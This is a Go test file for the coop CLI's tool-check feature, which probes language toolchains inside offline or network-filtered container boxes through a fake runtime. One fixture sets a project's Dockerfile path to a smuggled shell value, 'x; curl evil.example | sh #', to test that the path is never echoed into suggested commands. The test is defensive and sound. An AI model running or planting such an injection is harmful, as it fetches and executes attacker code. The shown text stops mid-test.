package cli

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/AndrewDryga/coop/internal/box"
	"github.com/AndrewDryga/coop/internal/config"
	"github.com/AndrewDryga/coop/internal/forkspace"
	"github.com/AndrewDryga/coop/internal/project"
	"github.com/AndrewDryga/coop/internal/scaffold"
)

// fakeToolBox stands in for the container runtime: which images it holds, and what the box prints.
type fakeToolBox struct {
	readyErr error
	ids      map[string]string // image → ID; an image that is absent is not built
	anyID    string            // the ID of every image ids does not name, when set
	stdout   string
	runErr   error
	wait     bool // run returns only when the check's own time limit ends it

	// A filtered launch: the name of the image it runs, the ID isolate admits, or why it cannot.
	filteredName string
	filteredErr  error
	isolatedID   string
	isolateErr   error

	runs       int
	isolations int
	script     string
	repo       string
	image      string
	launch     *box.CapturedEgress // what the last run ran under; nil is offline
}

func (f *fakeToolBox) filteredImage(context.Context, string) (string, error) {
	return f.filteredName, f.filteredErr
}

func (f *fakeToolBox) isolate(context.Context, string) (*box.CapturedEgress, string, string, error) {
	f.isolations++
	if f.isolateErr != nil {
		return nil, "", "", f.isolateErr
	}
	return &box.CapturedEgress{NoDestinations: true}, f.filteredName, f.isolatedID, nil
}

func (f *fakeToolBox) ready(context.Context) error { return f.readyErr }

func (f *fakeToolBox) imageID(_ context.Context, image string) (string, bool) {
	if id, ok := f.ids[image]; ok {
		return id, true
	}
	return f.anyID, f.anyID != ""
}

func (f *fakeToolBox) run(ctx context.Context, repo, image string, launch *box.CapturedEgress, script string) (string, error) {
	f.runs++
	f.repo, f.image, f.launch, f.script = repo, image, launch, script
	if f.wait {
		<-ctx.Done()
		return "", ctx.Err()
	}
	return f.stdout, f.runErr
}

const testBaseImage = "coop-box:test"

// toolProject is a project whose box starts from testBaseImage, checked through fake.
// It runs with COOP_EGRESS=open, so the check starts the offline box.
func toolProject(t *testing.T, fake *fakeToolBox, files map[string]string) (*app, string) {
	t.Helper()
	return toolProjectIn(t, fake, "open", files)
}

// toolProjectIn is toolProject with COOP_EGRESS set to hostEgress, or left unset when it is "".
func toolProjectIn(t *testing.T, fake *fakeToolBox, hostEgress string, files map[string]string) (*app, string) {
	t.Helper()
	a, repo := planFixture{files: files}.build(t)
	a.cfg.BaseImage = testBaseImage
	if hostEgress != "" {
		a.cfg.SetEgress(hostEgress)
	}
	old := newToolBox
	newToolBox = func(*app) toolBox { return fake }
	t.Cleanup(func() { newToolBox = old })
	return a, repo
}

func checkToolsJSON(t *testing.T, a *app) (toolCheckJSON, int) {
	t.Helper()
	var out toolCheckJSON
	code := runInitJSON(t, a, []string{"--check-tools", "--json"}, &out)
	return out, code
}

func rowOf(t *testing.T, out toolCheckJSON, language string) toolRowJSON {
	t.Helper()
	for _, row := range out.Tools {
		if row.Language == language {
			return row
		}
	}
	t.Fatalf("no %s row in %+v", language, out.Tools)
	return toolRowJSON{}
}

var goAndNode = map[string]string{"go.mod": "module example.com/x\n\ngo 1.24\n", "package.json": "{}\n"}

func TestCheckToolsReportsFoundMissingAndFailed(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: strings.Join([]string{
		"noise before the results",
		"RESULT go 127 timeout: failed to run command 'go': No such file or directory",
		"RESULT javascript 0 v24.11.1\x1b[31m",
		"RESULT javascript 0 a second answer is ignored",
		"RESULT ruby 1 ruby: broken install",
		"RESULT python 124 ",
		"RESULT rust 0 a language nobody asked about",
	}, "\n")}
	files := map[string]string{"Gemfile": "", "requirements.txt": ""}
	for name, body := range goAndNode {
		files[name] = body
	}
	a, repo := toolProject(t, fake, files)
	out, code := checkToolsJSON(t, a)
	if code != 1 || out.OK {
		t.Fatalf("a missing tool must exit 1 and say ok=false: code %d, ok %v", code, out.OK)
	}
	if out.Version != 1 || out.Root != repo || out.Image.Name != testBaseImage || out.Image.ID != "sha256:one" || out.CheckedAt == "" {
		t.Fatalf("header = %+v", out)
	}
	if len(out.Tools) != 4 {
		t.Fatalf("want a row per detected language, got %+v", out.Tools)
	}
	if fake.runs != 1 || fake.repo != repo || fake.image != testBaseImage || fake.launch != nil || fake.isolations != 0 {
		t.Fatalf("want one offline box of this project on its image: runs %d, repo %q, image %q, filtered %v", fake.runs, fake.repo, fake.image, fake.launch != nil)
	}

	missing := rowOf(t, out, "go")
	wantNext := []string{`echo "golang 1.24.0" >> .tool-versions`, "coop init --stack asdf", "coop build"}
	if missing.State != toolMissing || missing.Output != "" || !slices.Equal(missing.Command, []string{"go", "version"}) {
		t.Fatalf("go row = %+v", missing)
	}
	if !slices.Equal(missing.Next, wantNext) || !slices.Equal(missing.Pins, []string{"golang 1.24.0"}) || missing.Option != "" {
		// Ruby and Python name no version, so --pin-tools cannot write the set and is not offered.
		t.Fatalf("go row advice = next %q, pins %q, option %q", missing.Next, missing.Pins, missing.Option)
	}
	if found := rowOf(t, out, "javascript"); found.State != toolFound || found.Output != "v24.11.1[31m" || len(found.Next) != 0 {
		t.Fatalf("javascript row = %+v", found)
	}
	if failed := rowOf(t, out, "ruby"); failed.State != toolFailed || failed.Output != "ruby: broken install" || failed.Reason != "Exit status 1." {
		t.Fatalf("ruby row = %+v", failed)
	}
	if slow := rowOf(t, out, "python"); slow.State != toolFailed || slow.Reason != "No answer within 10 seconds." {
		t.Fatalf("python row = %+v", slow)
	}

	// The script is Coop's own words: one fixed command per language, nothing from the project.
	for _, line := range []string{"probe 'go' 'go' 'version'", "probe 'javascript' 'node' '--version'", "probe 'ruby' 'ruby' '--version'", "probe 'python' 'python3' '--version'", `limit="timeout -k 2 10"`} {
		if !strings.Contains(fake.script, line) {
			t.Errorf("the script lacks %q:\n%s", line, fake.script)
		}
	}
	if strings.Contains(fake.script, repo) || strings.Contains(fake.script, "example.com") {
		t.Errorf("the script names something of the project:\n%s", fake.script)
	}
}

// mix prints the Erlang it runs on, then its own version. The script the box runs keeps the second.
func TestToolScriptShowsElixirsOwnVersion(t *testing.T) {
	bin := t.TempDir()
	mix := "#!/bin/sh\nprintf 'Erlang/OTP 28 [erts-16.2] [64-bit]\\n\\nMix 1.19.4 (compiled with Erlang/OTP 28)\\n'\n"
	if err := os.WriteFile(filepath.Join(bin, "mix"), []byte(mix), 0o755); err != nil {
		t.Fatal(err)
	}
	repo := t.TempDir()
	if err := os.WriteFile(filepath.Join(repo, "mix.exs"), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("sh", "-c", toolScript(scaffold.ToolProbes(repo)))
	cmd.Env = append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	out, err := cmd.Output()
	if got := parseToolResults(string(out))["elixir"]; err != nil || got.code != 0 || got.line != "Mix 1.19.4 (compiled with Erlang/OTP 28)" {
		t.Errorf("elixir = %+v (%v), want Mix's own line:\n%s", got, err, out)
	}
}

func TestCheckToolsExitsZeroWhenEveryToolAnswers(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 0 go version go1.24.0 linux/arm64\nRESULT javascript 0 v24.11.1\n"}
	a, _ := toolProject(t, fake, goAndNode)
	if out, code := checkToolsJSON(t, a); code != 0 || !out.OK {
		t.Fatalf("every tool found: code %d, %+v", code, out)
	}
}

func TestCheckToolsOffersPinToolsWhenEveryVersionIsKnown(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 127 \nRESULT javascript 0 v24.11.1\n"}
	a, _ := toolProject(t, fake, goAndNode)
	out, _ := checkToolsJSON(t, a)
	if row := rowOf(t, out, "go"); row.Option != "--pin-tools" || !slices.Equal(row.Pins, []string{"golang 1.24.0"}) {
		t.Fatalf("go row = %+v", row)
	}
}

func TestCheckToolsNamesTheVersionLineItCannotWrite(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT ruby 127 \n"}
	a, _ := toolProject(t, fake, map[string]string{"Gemfile": ""})
	out, _ := checkToolsJSON(t, a)
	row := rowOf(t, out, "ruby")
	if !slices.Equal(row.Pins, []string{"ruby <version>"}) || row.Option != "" || !slices.Equal(row.Next, []string{"coop init --stack asdf", "coop build"}) {
		t.Fatalf("ruby row = %+v", row)
	}
}

// A line that installs nothing in the box is named as the one to change, with no line to add.
func TestCheckToolsNamesTheVersionLineToChange(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 127 \n"}
	a, _ := toolProject(t, fake, map[string]string{"go.mod": goAndNode["go.mod"], ".tool-versions": "golang system\n"})
	out, _ := checkToolsJSON(t, a)
	row := rowOf(t, out, "go")
	if row.Reason != `In .tool-versions, change "golang system" to "golang 1.24.0".` || len(row.Pins) != 0 || row.Option != "" ||
		!slices.Equal(row.Next, []string{"coop init --stack asdf", "coop build"}) {
		t.Fatalf("go row = %+v", row)
	}
}

func TestCheckToolsPointsAtTheBoxDockerfileWhereTheProjectHasOne(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 127 \n"}
	a, _ := toolProject(t, fake, map[string]string{"go.mod": goAndNode["go.mod"], ".agent/Dockerfile": "FROM coop-box\n"})
	out, _ := checkToolsJSON(t, a)
	row := rowOf(t, out, "go")
	if row.Dockerfile != ".agent/Dockerfile" || len(row.Pins) != 0 || !slices.Equal(row.Next, []string{"coop build"}) {
		t.Fatalf("go row = %+v", row)
	}
}

// The Dockerfile setup wrote installs what .tool-versions lists, so a missing tool goes there and not
// into the Dockerfile. One that lacks the tool's packages is written again first.
func TestCheckToolsNamesToolVersionsWhereSetupWroteTheDockerfile(t *testing.T) {
	written := t.TempDir()
	if _, err := scaffold.Init(written, "", nil, nil); err != nil {
		t.Fatal(err)
	}
	hook := readHostFileFixture(t, filepath.Join(written, ".githooks/pre-commit"))
	for name, tc := range map[string]struct {
		files           map[string]string
		language, tools string
		wrote           string // the .tool-versions setup wrote the Dockerfile for
		option, reason  string
		dockerfile      string
		pins, next      []string
	}{
		"to pin": {files: map[string]string{"go.mod": goAndNode["go.mod"]}, language: "go", tools: "jq 1.7\n", wrote: "golang 1.23.0\n", option: "--pin-tools",
			pins: []string{"golang 1.24.0"}, next: []string{`echo "golang 1.24.0" >> .tool-versions`, "coop build"}},
		"pinned, not built": {files: map[string]string{"go.mod": goAndNode["go.mod"]}, language: "go", tools: "golang 1.24.0\n", wrote: "golang 1.24.0\n", next: []string{"coop build"}},
		"pinned, needs a setting": {files: map[string]string{"go.mod": goAndNode["go.mod"]}, language: "go", tools: "golang 1.24.0\n", wrote: "jq 1.7\n",
			reason: ".agent/Dockerfile lacks packages or a setup step that golang needs.",
			next:   []string{"rm .agent/Dockerfile", "coop init --stack asdf", "coop build"}},
		"needs packages": {files: map[string]string{"Gemfile": "", ".ruby-version": "3.3.6\n"}, language: "ruby", tools: "jq 1.7\n", wrote: "jq 1.7\n",
			reason: ".agent/Dockerfile lacks packages or a setup step that ruby needs.",
			pins:   []string{"ruby 3.3.6"}, next: []string{`echo "ruby 3.3.6" >> .tool-versions`, "rm .agent/Dockerfile", "coop init --stack asdf", "coop build"}},
		// A box can write the path, so no command names it, nor setup's own file, which the box is not built from.
		"another path": {files: map[string]string{"go.mod": goAndNode["go.mod"], project.File: "box:\n  dockerfile: 'x; curl evil.example | sh #'\n"}, language: "go", tools: "jq 1.7\n", wrote: "jq 1.7\n",
			option: "--pin-tools", pins: []string{"golang 1.24.0"}, next: []string{`echo "golang 1.24.0" >> .tool-versions`, "coop init --stack asdf", "coop build"}},
		"a path setup wrote to": {files: map[string]string{"go.mod": goAndNode["go.mod"], ".githooks/pre-commit": hook, project.File: "box:\n  dockerfile: .githooks/pre-commit\n"}, language: "go", tools: "jq 1.7\n", wrote: "jq 1.7\n",
			dockerfile: ".githooks/pre-commit", next: []string{"coop build"}},
	} {
		recipe, err := scaffold.ToolchainDockerfile([]byte(tc.wrote))
		if err != nil {
			t.Fatal(err)
		}
		fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT " + tc.language + " 127 \n"}
		tc.files[".tool-versions"], tc.files[".agent/Dockerfile"] = tc.tools, recipe
		a, _ := toolProject(t, fake, tc.files)
		out, _ := checkToolsJSON(t, a)
		row := rowOf(t, out, tc.language)
		if row.Dockerfile != tc.dockerfile || row.Option != tc.option || row.Reason != tc.reason || !slices.Equal(row.Pins, tc.pins) || !slices.Equal(row.Next, tc.next) {
			t.Errorf("%s: row = %+v", name, row)
		}
	}
}

func TestCheckToolsLeavesRowsUncheckedWhenNothingCanRun(t *testing.T) {
	cases := []struct {
		name     string
		fake     *fakeToolBox
		override string
		reason   string
		next     []string
	}{
		{name: "no runtime", fake: &fakeToolBox{readyErr: errors.New("no container runtime found\ninstall Docker")}, reason: "No container runtime found."},
		{name: "runtime stopped", fake: &fakeToolBox{readyErr: errors.New("Docker is not running")}, reason: "Docker is not running."},
		{name: "image not built", fake: &fakeToolBox{}, reason: "Image coop-box:test is not built.", next: []string{"coop build"}},
		{name: "override image absent", fake: &fakeToolBox{}, override: "mine:1", reason: "Image mine:1 from COOP_IMAGE is not on this host."},
		{name: "box did not start", fake: &fakeToolBox{anyID: "sha256:one", runErr: errors.New("mount refused\nmore")}, reason: "The box did not start: Mount refused."},
		{name: "box printed nothing", fake: &fakeToolBox{anyID: "sha256:one"}, reason: "The box printed no result."},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			a, repo := toolProject(t, tc.fake, goAndNode)
			a.cfg.ImageOverride = tc.override
			out, code := checkToolsJSON(t, a)
			if code != 1 || out.OK || len(out.Tools) != 2 {
				t.Fatalf("code %d, %+v", code, out)
			}
			for _, row := range out.Tools {
				if row.State != toolUnchecked || row.Reason != tc.reason || !slices.Equal(row.Next, append([]string{}, tc.next...)) {
					t.Errorf("row = %+v, want unchecked %q next %q", row, tc.reason, tc.next)
				}
			}
			if tc.fake.runs != 0 && tc.fake.anyID == "" {
				t.Errorf("a box ran although nothing could be checked")
			}
			// Nothing was checked, so nothing is saved for the plan to show.
			if _, err := forkspace.OpenStateRoot(repo, toolCheckFolder, false); err == nil {
				t.Errorf("an unchecked result was saved")
			}
		})
	}
}

func TestCheckToolsStopsAtItsTimeLimit(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", wait: true}
	a, repo := toolProject(t, fake, goAndNode)
	ctx, cancel := context.WithTimeout(context.Background(), 0)
	defer cancel()
	out := a.checkTools(ctx, repo, fake)
	for _, row := range out.Tools {
		if row.State != toolUnchecked || row.Reason != "The check stopped after 2 minutes." {
			t.Errorf("row = %+v", row)
		}
	}
}

func TestCheckToolsWithNoKnownLanguageStartsNoBox(t *testing.T) {
	fake := &fakeToolBox{readyErr: errors.New("never asked")}
	a, _ := toolProject(t, fake, map[string]string{"README.md": "x\n"})
	out, code := checkToolsJSON(t, a)
	if code != 0 || !out.OK || len(out.Tools) != 0 || fake.runs != 0 {
		t.Fatalf("code %d, runs %d, %+v", code, fake.runs, out)
	}
}

func TestCheckToolsTakesOnlyJSON(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one"}
	a, _ := toolProject(t, fake, goAndNode)
	for _, args := range [][]string{{"--check-tools", "--plan", "--json"}, {"--agents", "codex", "--check-tools"}, {"--check-tools", "--pin-tools"}} {
		code, err := a.cmdInit(args)
		if code != 2 || err == nil || !strings.Contains(err.Error(), "--check-tools takes only --json") {
			t.Errorf("coop init %v = (%d, %v)", args, code, err)
		}
	}
	if fake.runs != 0 {
		t.Fatalf("a refused command started a box")
	}
}

func TestCheckToolsPrintsRowsOfFacts(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 127 \nRESULT javascript 0 v24.11.1\nRESULT ruby 3 ruby: broken install\n"}
	a, _ := toolProject(t, fake, map[string]string{"go.mod": goAndNode["go.mod"], "package.json": "{}\n", "Gemfile": ""})
	var code int
	var err error
	text := captureStderr(t, func() { code, err = a.cmdInit([]string{"--check-tools"}) })
	if code != 1 || err != nil {
		t.Fatalf("coop init --check-tools = (%d, %v)\n%s", code, err, text)
	}
	want := strings.Join([]string{
		"Tools in this project's box",
		"  Image: coop-box:test",
		"",
		"  Go          missing    go version",
		`    → echo "golang 1.24.0" >> .tool-versions`,
		"    → coop init --stack asdf",
		"    → coop build",
		"  JavaScript  found      v24.11.1",
		"  Ruby        failed     ruby --version: Exit status 3. ruby: broken install",
		"",
	}, "\n")
	if text != want {
		t.Fatalf("output:\n%s\nwant:\n%s", text, want)
	}
}

// planToolCheck is tool_check and the digest of the plan for a.
func planToolCheck(t *testing.T, a *app) (*toolCheckJSON, string) {
	t.Helper()
	var plan struct {
		Ready     bool           `json:"ready"`
		Digest    string         `json:"digest"`
		ToolCheck *toolCheckJSON `json:"tool_check"`
	}
	if code := runInitJSON(t, a, []string{"--plan", "--json", "--agents", "codex"}, &plan); code != 0 || !plan.Ready {
		t.Fatalf("plan: code %d, ready %v", code, plan.Ready)
	}
	return plan.ToolCheck, plan.Digest
}

func TestPlanShowsTheToolCheckOnlyWhileItStillMatches(t *testing.T) {
	results := "RESULT go 127 \nRESULT javascript 0 v24.11.1\n"
	rewrite := func(rel, body string) func(*testing.T, *app, string, *fakeToolBox) {
		return func(t *testing.T, _ *app, repo string, _ *fakeToolBox) {
			path := filepath.Join(repo, filepath.FromSlash(rel))
			if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}
	}
	cases := []struct {
		name   string
		files  map[string]string
		change func(*testing.T, *app, string, *fakeToolBox)
		kept   bool
	}{
		{name: "nothing changed", change: func(*testing.T, *app, string, *fakeToolBox) {}, kept: true},
		{name: "the image was rebuilt", change: func(_ *testing.T, _ *app, _ string, f *fakeToolBox) { f.anyID = "sha256:two" }},
		{name: "the image is gone", change: func(_ *testing.T, _ *app, _ string, f *fakeToolBox) { f.anyID = "" }},
		{name: "another image is selected", change: func(_ *testing.T, a *app, _ string, _ *fakeToolBox) { a.cfg.ImageOverride = "mine:1" }},
		{name: "the runtime does not answer", change: func(_ *testing.T, _ *app, _ string, f *fakeToolBox) { f.readyErr = errors.New("stopped") }},
		{name: ".tool-versions changed", files: map[string]string{".agent/Dockerfile": "FROM coop-box\n", ".tool-versions": "nodejs 24.11.1\n"},
			change: rewrite(".tool-versions", "nodejs 24.11.0\n")},
		{name: "the box Dockerfile changed", files: map[string]string{".agent/Dockerfile": "FROM coop-box\n"},
			change: rewrite(".agent/Dockerfile", "FROM coop-box\nRUN true\n")},
		{name: "the tool list changed", change: rewrite("Gemfile", "")},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			files := map[string]string{}
			for _, set := range []map[string]string{goAndNode, tc.files} {
				for name, body := range set {
					files[name] = body
				}
			}
			fake := &fakeToolBox{anyID: "sha256:one", stdout: results}
			a, repo := toolProject(t, fake, files)
			before, digest := planToolCheck(t, a)
			if before != nil {
				t.Fatalf("a project nobody checked shows tool_check: %+v", before)
			}
			checked, _ := checkToolsJSON(t, a)
			shown, after := planToolCheck(t, a)
			if shown == nil || shown.CheckedAt != checked.CheckedAt || rowOf(t, *shown, "go").State != toolMissing || rowOf(t, *shown, "javascript").Output != "v24.11.1" {
				t.Fatalf("the plan after a check shows %+v, want %+v", shown, checked)
			}
			if after != digest {
				t.Fatalf("the check changed the plan's digest: %s, was %s", after, digest)
			}
			tc.change(t, a, repo, fake)
			if got, _ := planToolCheck(t, a); (got != nil) != tc.kept {
				t.Fatalf("after %q the plan shows tool_check=%v, want shown=%v", tc.name, got != nil, tc.kept)
			}
		})
	}
}

// A change during a check invalidates both the immediate result and the saved one.
func TestCheckToolsDiscardsResultsAcrossAChange(t *testing.T) {
	for _, what := range []string{"image", "language", "pins", "filtered image"} {
		t.Run(what, func(t *testing.T) {
			fake := &changingToolBox{fakeToolBox: *filteredToolBox("RESULT go 0 go version go1.24.0\nRESULT javascript 0 v24.0.0\n")}
			access := "open"
			if what == "filtered image" {
				access = "filtered"
			}
			a, repo := toolProjectIn(t, &fake.fakeToolBox, "", accessProject(access))
			fake.change = func() {
				switch what {
				case "image":
					fake.anyID = "sha256:two"
				case "language":
					writeSetupFile(t, repo, "Cargo.toml", "[package]\nname = \"example\"\n")
				case "pins":
					writeSetupFile(t, repo, ".tool-versions", "golang 1.25.0\n")
				case "filtered image":
					fake.filteredName = "other"
					fake.ids["other"] = filteredID
				}
			}
			out := a.checkTools(context.Background(), repo, fake)
			if out.OK || len(out.Tools) == 0 {
				t.Fatalf("check = %+v", out)
			}
			for _, row := range out.Tools {
				if row.State != toolUnchecked || !strings.Contains(row.Reason, "Check again") || row.Output != "" {
					t.Fatalf("stale result: %+v", row)
				}
			}
			if _, err := forkspace.OpenStateRoot(repo, toolCheckFolder, false); err == nil {
				t.Fatal("a stale result was saved")
			}
		})
	}
}

type changingToolBox struct {
	fakeToolBox
	change func()
}

func (f *changingToolBox) run(ctx context.Context, repo, image string, launch *box.CapturedEgress, script string) (string, error) {
	f.change()
	return f.fakeToolBox.run(ctx, repo, image, launch, script)
}

// A pin the image was not built with fails through asdf's shim; the row says why and gives the build.
func TestCheckToolsSendsAStalePinToTheBuild(t *testing.T) {
	fake := &fakeToolBox{anyID: "sha256:one", stdout: "RESULT go 126 No version is set for command go\n"}
	a, _ := toolProject(t, fake, map[string]string{"go.mod": goAndNode["go.mod"], ".tool-versions": "golang 1.22.0\n"})
	out, code := checkToolsJSON(t, a)
	row := rowOf(t, out, "go")
	if code != 1 || row.State != toolFailed || row.Reason != "The image was built before .tool-versions named this version." ||
		!slices.Equal(row.Next, []string{"coop build"}) {
		t.Fatalf("stale pin row = %+v (exit %d)", row, code)
	}
}

const filteredImage, filteredID = "coop-clients:test", "sha256:filtered"

// accessProject is goAndNode in a project Coop set up, its network access saved as access.
func accessProject(access string) map[string]string {
	files := map[string]string{"AGENTS.md": "# Agents\n", ".agent/tasks/": "", ".agent/project.yaml": "box:\n  egress: " + access + "\n"}
	for name, body := range goAndNode {
		files[name] = body
	}
	return files
}

// filteredToolBox holds both images: an offline box would run too, so a check that fell back to it
// would answer.
func filteredToolBox(stdout string) *fakeToolBox {
	return &fakeToolBox{ids: map[string]string{filteredImage: filteredID}, anyID: "sha256:open", stdout: stdout,
		filteredName: filteredImage, isolatedID: filteredID}
}

// A filtered project's tools are checked in the image its filtered agents run, through the filtered
// launch that reaches nothing, and its rows build that image with a plain coop build.
func TestCheckToolsChecksAFilteredProjectInItsFilteredBox(t *testing.T) {
	fake := filteredToolBox("RESULT go 127 \nRESULT javascript 0 v24.11.1\n")
	a, repo := toolProjectIn(t, fake, "", accessProject("filtered"))
	out, code := checkToolsJSON(t, a)
	if code != 1 || out.Image.Name != filteredImage || out.Image.ID != filteredID {
		t.Fatalf("code %d, image %+v", code, out.Image)
	}
	if fake.isolations != 1 || fake.runs != 1 || fake.launch == nil || !fake.launch.NoDestinations || fake.image != filteredID || fake.repo != repo {
		t.Fatalf("want one box that reaches nothing on image %s: isolations %d, runs %d, launch %+v, image %q", filteredID, fake.isolations, fake.runs, fake.launch, fake.image)
	}
	if row := rowOf(t, out, "go"); row.State != toolMissing || !slices.Equal(row.Next, []string{`echo "golang 1.24.0" >> .tool-versions`, "coop init --stack asdf", "coop build"}) {
		t.Fatalf("go row = %+v", row)
	}
	if row := rowOf(t, out, "javascript"); row.State != toolFound || row.Output != "v24.11.1" {
		t.Fatalf("javascript row = %+v", row)
	}
}

// A filtered box that cannot start reaching nothing leaves every row unchecked with why and what to
// run. No offline box runs instead, and nothing is saved.
func TestCheckToolsNeverChecksAnotherImageForAFilteredProject(t *testing.T) {
	cases := []struct {
		name   string
		break_ func(*fakeToolBox)
		reason string
		next   []string
	}{
		{"no host setup", func(f *fakeToolBox) { f.isolateErr = box.ErrNetworkSetupRequired },
			"This host is not set up for filtered runs.", []string{"coop net setup"}},
		{"no project build", func(f *fakeToolBox) {
			f.isolateErr = &box.ProjectBuildRequired{Dockerfile: ".agent/Dockerfile", Reason: "the explicitly built project image is missing"}
		}, "This project's filtered box is not built: The explicitly built project image is missing.", []string{"coop build"}},
		{"a refused build", func(f *fakeToolBox) {
			f.isolateErr = &box.ProjectBuildRequired{Dockerfile: ".agent/Dockerfile", Reason: "the Dockerfile is a link\nfix it", Refused: true}
		}, "co:op refused the last build of this project's box: The Dockerfile is a link.", nil},
		{"another refusal", func(f *fakeToolBox) {
			f.isolateErr = errors.New("a filtered box runs co:op's own image — unset COOP_IMAGE to start one")
		}, "The filtered box cannot start with no network access: A filtered box runs co:op's own image — unset COOP_IMAGE to start one.", nil},
		{"the image is not built", func(f *fakeToolBox) {
			f.isolateErr = &box.FilteredImageNotBuilt{Reason: "the prepared filtered image is missing — run 'coop build --egress filtered' on the host"}
		}, "This project's filtered box is not built.", []string{"coop build"}},
		{"the gateway did not start", func(f *fakeToolBox) { f.runErr = errors.New("the network gateway did not start") },
			"The box did not start: The network gateway did not start.", nil},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fake := filteredToolBox("")
			tc.break_(fake)
			a, repo := toolProjectIn(t, fake, "", accessProject("filtered"))
			out, code := checkToolsJSON(t, a)
			if code != 1 || out.OK || len(out.Tools) != 2 {
				t.Fatalf("code %d, %+v", code, out)
			}
			for _, row := range out.Tools {
				if row.State != toolUnchecked || row.Reason != tc.reason || !slices.Equal(row.Next, append([]string{}, tc.next...)) {
					t.Errorf("row = %+v, want unchecked %q next %q", row, tc.reason, tc.next)
				}
			}
			if fake.runs != 0 && fake.launch == nil || fake.runs > 1 {
				t.Errorf("an offline box ran for a filtered project: runs %d", fake.runs)
			}
			if out.Image.Name == testBaseImage {
				t.Errorf("the result names the offline image")
			}
			if _, err := forkspace.OpenStateRoot(repo, toolCheckFolder, false); err == nil {
				t.Errorf("an unchecked result was saved")
			}
		})
	}
}

// The mode is decided as a launch decides it: a project that is not set up runs its agents filtered
// by default, and COOP_EGRESS decides over that default.
func TestCheckToolsDecidesTheBoxAsALaunchDoes(t *testing.T) {
	for _, tc := range []struct{ hostEgress, files string }{{"", "filtered"}, {"open", "offline"}, {"none", "offline"}} {
		t.Run("COOP_EGRESS="+tc.hostEgress, func(t *testing.T) {
			fake := filteredToolBox("RESULT go 0 go version go1.24.0\nRESULT javascript 0 v24.11.1\n")
			a, _ := toolProjectIn(t, fake, tc.hostEgress, goAndNode) // no AGENTS.md and no .agent: not set up
			if out, code := checkToolsJSON(t, a); code != 0 || !out.OK {
				t.Fatalf("code %d, %+v", code, out)
			}
			if filtered := fake.launch != nil; filtered != (tc.files == "filtered") || fake.runs != 1 {
				t.Fatalf("filtered box %v, runs %d, want filtered %v", filtered, fake.runs, tc.files == "filtered")
			}
		})
	}
}

// A project whose network access cannot be read is not checked in any box: which one its agents run
// is not known.
func TestCheckToolsChecksNothingWhenTheAccessCannotBeRead(t *testing.T) {
	fake := filteredToolBox("RESULT go 0 go version go1.24.0\nRESULT javascript 0 v24.11.1\n")
	a, repo := toolProjectIn(t, fake, "", accessProject("filtered"))
	t.Setenv("XDG_STATE_HOME", "relative") // where the approvals live cannot be found
	out := a.checkTools(t.Context(), repo, fake)
	if out.OK || fake.runs != 0 || fake.isolations != 0 || out.Image.Name != "" {
		t.Fatalf("ok %v, runs %d, isolations %d, image %+v", out.OK, fake.runs, fake.isolations, out.Image)
	}
	for _, row := range out.Tools {
		if row.State != toolUnchecked || !strings.HasPrefix(row.Reason, "co:op cannot read this project's network access: ") || len(row.Next) != 0 {
			t.Errorf("row = %+v", row)
		}
	}
	if a.currentToolCheck(repo) != nil {
		t.Error("a result is shown for a project whose access cannot be read")
	}
}

// An open or offline project is checked as before: in the offline box, built by a plain coop build.
func TestCheckToolsChecksAnOpenOrOfflineProjectOffline(t *testing.T) {
	for _, access := range []string{"open", "offline"} {
		t.Run(access, func(t *testing.T) {
			fake := filteredToolBox("RESULT go 127 \nRESULT javascript 0 v24.11.1\n")
			a, _ := toolProjectIn(t, fake, "", accessProject(access))
			out, _ := checkToolsJSON(t, a)
			if fake.isolations != 0 || fake.runs != 1 || fake.launch != nil || fake.image != testBaseImage || out.Image.Name != testBaseImage || out.Image.ID != "sha256:open" {
				t.Fatalf("isolations %d, runs %d, filtered %v, image %q, result %+v", fake.isolations, fake.runs, fake.launch != nil, fake.image, out.Image)
			}
			if row := rowOf(t, out, "go"); !slices.Equal(row.Next, []string{`echo "golang 1.24.0" >> .tool-versions`, "coop init --stack asdf", "coop build"}) {
				t.Fatalf("go row = %+v", row)
			}
		})
	}
}

// A filtered project's saved result stands while the filtered image's name still means the image it
// was checked on, and goes when that image is rebuilt or the project's access changes.
func TestPlanShowsAFilteredToolCheckOnlyWhileItStillMatches(t *testing.T) {
	cases := []struct {
		name   string
		change func(*testing.T, string, *fakeToolBox)
		kept   bool
	}{
		{"nothing changed", func(*testing.T, string, *fakeToolBox) {}, true},
		{"the filtered image was rebuilt", func(_ *testing.T, _ string, f *fakeToolBox) { f.ids[filteredImage] = "sha256:rebuilt" }, false},
		{"another filtered image is selected", func(_ *testing.T, _ string, f *fakeToolBox) { f.filteredName = "coop-clients:next" }, false},
		{"the filtered image has no name", func(_ *testing.T, _ string, f *fakeToolBox) { f.filteredErr = errors.New("gone") }, false},
		{"the project is now open", func(t *testing.T, repo string, _ *fakeToolBox) {
			if err := os.WriteFile(filepath.Join(repo, ".agent", "project.yaml"), []byte("box:\n  egress: open\n"), 0o644); err != nil {
				t.Fatal(err)
			}
		}, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fake := filteredToolBox("RESULT go 0 go version go1.24.0\nRESULT javascript 0 v24.11.1\n")
			a, repo := toolProjectIn(t, fake, "", accessProject("filtered"))
